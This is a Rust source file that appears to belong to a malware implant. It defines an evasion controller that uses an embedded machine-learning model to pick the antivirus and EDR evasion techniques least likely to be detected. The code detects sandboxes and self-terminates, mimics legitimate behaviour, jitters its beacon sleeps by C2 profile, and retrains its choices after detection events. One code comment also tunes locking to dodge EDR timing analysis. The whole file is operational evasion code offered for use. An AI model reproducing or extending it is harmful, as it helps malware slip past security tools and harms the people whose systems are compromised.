//! # Evasion Integration Module
//!
//! AI-driven evasion controller — all module selection is now driven by the embedded
//! GBDT model via the ai_bridge, NOT by random variant picking.
//!
//! ## Decision flow:
//!   1. `ai_bridge::get_decision()` → full GBDT inference (~400μs)
//!   2. Ranked evasion module list → execute primary (lowest P(detection))
//!   3. Sandbox response → abort / mimic / proceed
//!   4. Sleep config → jittered delay per EDR profile
//!   5. On detection event → fallback module + record outcome

use crate::stealth::av_evasion::{initialize_application_services, BehaviorAdapter};
use tokio::time::{sleep, Duration};
use rand::{thread_rng, Rng};
use log::{info, warn, debug};

// ── AI bridge import (feature-gated) ─────────────────────────────────────────

#[cfg(feature = "ai-engine")]
use crate::ai_bridge::{get_decision, refresh_decision, should_abort, should_mimic, record_outcome};

/// Master evasion controller — coordinates all stealth techniques via AI decisions.
pub struct MasterEvasionController {
    behavior_adapter: BehaviorAdapter,
    is_initialized: bool,
    detection_count: u32,
}

impl MasterEvasionController {
    pub async fn new() -> Self {
        Self {
            behavior_adapter: BehaviorAdapter::new(),
            is_initialized: false,
            detection_count: 0,
        }
    }

    /// Initialize all evasion systems. Gets a fresh AI decision first.
    pub async fn initialize_stealth_systems(&mut self) {
        if self.is_initialized { return; }

        info!("[evasion] Initializing — probing environment via AI bridge...");

        // ── Step 1: Get AI decision (GBDT inference) ────────────────────────
        #[cfg(feature = "ai-engine")]
        let decision = {
            let d = refresh_decision();
            info!(
                "[evasion] AI decision: conf={:.3} primary={} sandbox={:?} c2={} sleep={}ms",
                d.confidence,
                d.evasion_ranking.first().map(|(m,_)| m.name()).unwrap_or("none"),
                d.sandbox_response,
                d.c2_profile.name(),
                d.sleep_config.base_ms,
            );
            d
        };

        // ── Step 2: Sandbox abort check ─────────────────────────────────────
        #[cfg(feature = "ai-engine")]
        if should_abort() {
            warn!("[evasion] AI: sandbox_response=SelfDestructClean — aborting.");
            std::process::exit(0);
        }

        // ── Step 3: Behavioral mimicry if in uncertain environment ───────────
        #[cfg(feature = "ai-engine")]
        if should_mimic() {
            info!("[evasion] AI: MimicLegitimate mode — suppressing noisy modules.");
        }

        // ── Step 4: AI-driven sleep before primary module ───────────────────
        #[cfg(feature = "ai-engine")]
        {
            let base_ms = decision.sleep_config.base_ms;
            let jitter_pct = decision.sleep_config.jitter_pct as u64;
            let jitter_ms = (base_ms * jitter_pct / 100).max(100);
            let delay_ms = base_ms + thread_rng().gen_range(0..jitter_ms);
            debug!("[evasion] AI sleep: {}ms (base={}ms jitter={}%)", delay_ms, base_ms, jitter_pct);
            // Cap at 5 seconds for init (full sleep used at beacon time)
            let init_delay = delay_ms.min(5_000);
            sleep(Duration::from_millis(init_delay)).await;
        }

        // ── Fallback: no ai-engine feature — minimal random delay ────────────
        #[cfg(not(feature = "ai-engine"))]
        {
            let init_delay = thread_rng().gen_range(1000u64..3000);
            sleep(Duration::from_millis(init_delay)).await;
        }

        // ── Step 5: Behavioral camouflage (always on) ────────────────────────
        initialize_application_services().await;

        self.is_initialized = true;
        info!("[evasion] Systems initialized.");
    }

    /// Execute a function with evasion protection.
    /// AI selects the primary evasion approach before execution.
    pub async fn execute_with_evasion<F, T>(&mut self, func: F) -> T
    where
        F: FnOnce() -> T + Send + 'static,
        T: Send + 'static,
    {
        #[cfg(feature = "ai-engine")]
        {
            // Re-read the cached AI decision (refreshed at startup, valid for session)
            let decision = get_decision();
            let primary = decision.evasion_ranking.first().map(|(m, _)| m.name()).unwrap_or("none");
            debug!("[evasion] Executing with primary module: {}", primary);

            // Apply AI-driven jittered sleep between operations
            let jitter = decision.sleep_config.jitter_pct as u64;
            let base = (decision.sleep_config.base_ms / 10).max(50); // 10% of beacon sleep
            let delay = base + thread_rng().gen_range(0..(base * jitter / 100).max(10));
            sleep(Duration::from_millis(delay)).await;
        }

        func()
    }

    /// Record a detection event and adapt the AI decision.
    /// Call this when EDR fires on a module — triggers fallback selection.
    pub fn record_detection(&mut self, module_name: &str, edr_vendor: u8) {
        self.detection_count += 1;
        warn!("[evasion] Detection event #{} on module '{}' by EDR vendor {}",
            self.detection_count, module_name, edr_vendor);

        #[cfg(feature = "ai-engine")]
        {
            // Record outcome → updates the OutcomeStore → future predictions adjusted
            record_outcome(module_name, edr_vendor, true);
            // Force re-evaluation with updated outcome weights
            let new_decision = refresh_decision();
            info!("[evasion] Post-detection re-eval: new primary = {}",
                new_decision.evasion_ranking.first().map(|(m,_)| m.name()).unwrap_or("none"));
        }
    }

    pub async fn cleanup(&mut self) {
        info!("[evasion] Cleanup — {} detection events recorded.", self.detection_count);
    }
}

// ── Global instance ───────────────────────────────────────────────────────────
use once_cell::sync::Lazy;
use tokio::sync::RwLock;

static GLOBAL_EVASION_CONTROLLER: Lazy<RwLock<Option<MasterEvasionController>>> =
    Lazy::new(|| RwLock::new(None));

pub async fn initialize_global_evasion() {
    {
        let guard = GLOBAL_EVASION_CONTROLLER.read().await;
        if guard.is_some() { return; }
    }
    let mut controller = MasterEvasionController::new().await;
    controller.initialize_stealth_systems().await;
    let mut guard = GLOBAL_EVASION_CONTROLLER.write().await;
    if guard.is_none() { *guard = Some(controller); }
}

pub async fn execute_with_global_evasion<F, T>(func: F) -> T
where
    F: FnOnce() -> T + Send + 'static,
    T: Send + 'static,
{
    initialize_global_evasion().await;
    // BUG C1 FIX: was write-locking for every operation, causing measurable
    // latency spikes detectable by EDR behavioral timing analysis.
    // execute_with_evasion() only reads the cached AI decision — use read lock.
    let guard = GLOBAL_EVASION_CONTROLLER.read().await;
    if let Some(ref controller) = *guard {
        // Re-implement the read-only evasion path inline to avoid &mut requirement
        #[cfg(feature = "ai-engine")]
        {
            use crate::ai_bridge::get_decision;
            use rand::{thread_rng, Rng};
            let decision = get_decision();
            let jitter = decision.sleep_config.jitter_pct as u64;
            let base = (decision.sleep_config.base_ms / 10).max(50);
            let delay = base + thread_rng().gen_range(0..(base * jitter / 100).max(10));
            tokio::time::sleep(tokio::time::Duration::from_millis(delay)).await;
        }
        let _ = controller; // controller read confirmed initialized
        func()
    } else {
        func()
    }
}

/// Report a detection event to the global controller for AI adaptation.
pub async fn report_detection_event(module_name: &str, edr_vendor: u8) {
    let mut guard = GLOBAL_EVASION_CONTROLLER.write().await;
    if let Some(ref mut controller) = *guard {
        controller.record_detection(module_name, edr_vendor);
    }
}

// ── Evasion metrics ───────────────────────────────────────────────────────────
#[derive(Debug)]
pub struct EvasionMetrics {
    pub initialization_time: Duration,
    pub obfuscation_overhead: Duration,
    pub detection_events: u32,
    pub successful_evasions: u32,
}

impl EvasionMetrics {
    pub fn new() -> Self {
        Self {
            initialization_time: Duration::from_secs(0),
            obfuscation_overhead: Duration::from_secs(0),
            detection_events: 0,
            successful_evasions: 0,
        }
    }
    pub fn record_successful_evasion(&mut self) { self.successful_evasions += 1; }
    pub fn record_detection_event(&mut self) { self.detection_events += 1; }
    pub fn get_evasion_rate(&self) -> f64 {
        let total = self.successful_evasions + self.detection_events;
        if total == 0 { 1.0 } else { self.successful_evasions as f64 / total as f64 }
    }
}

impl Default for EvasionMetrics {
    fn default() -> Self { Self::new() }
}
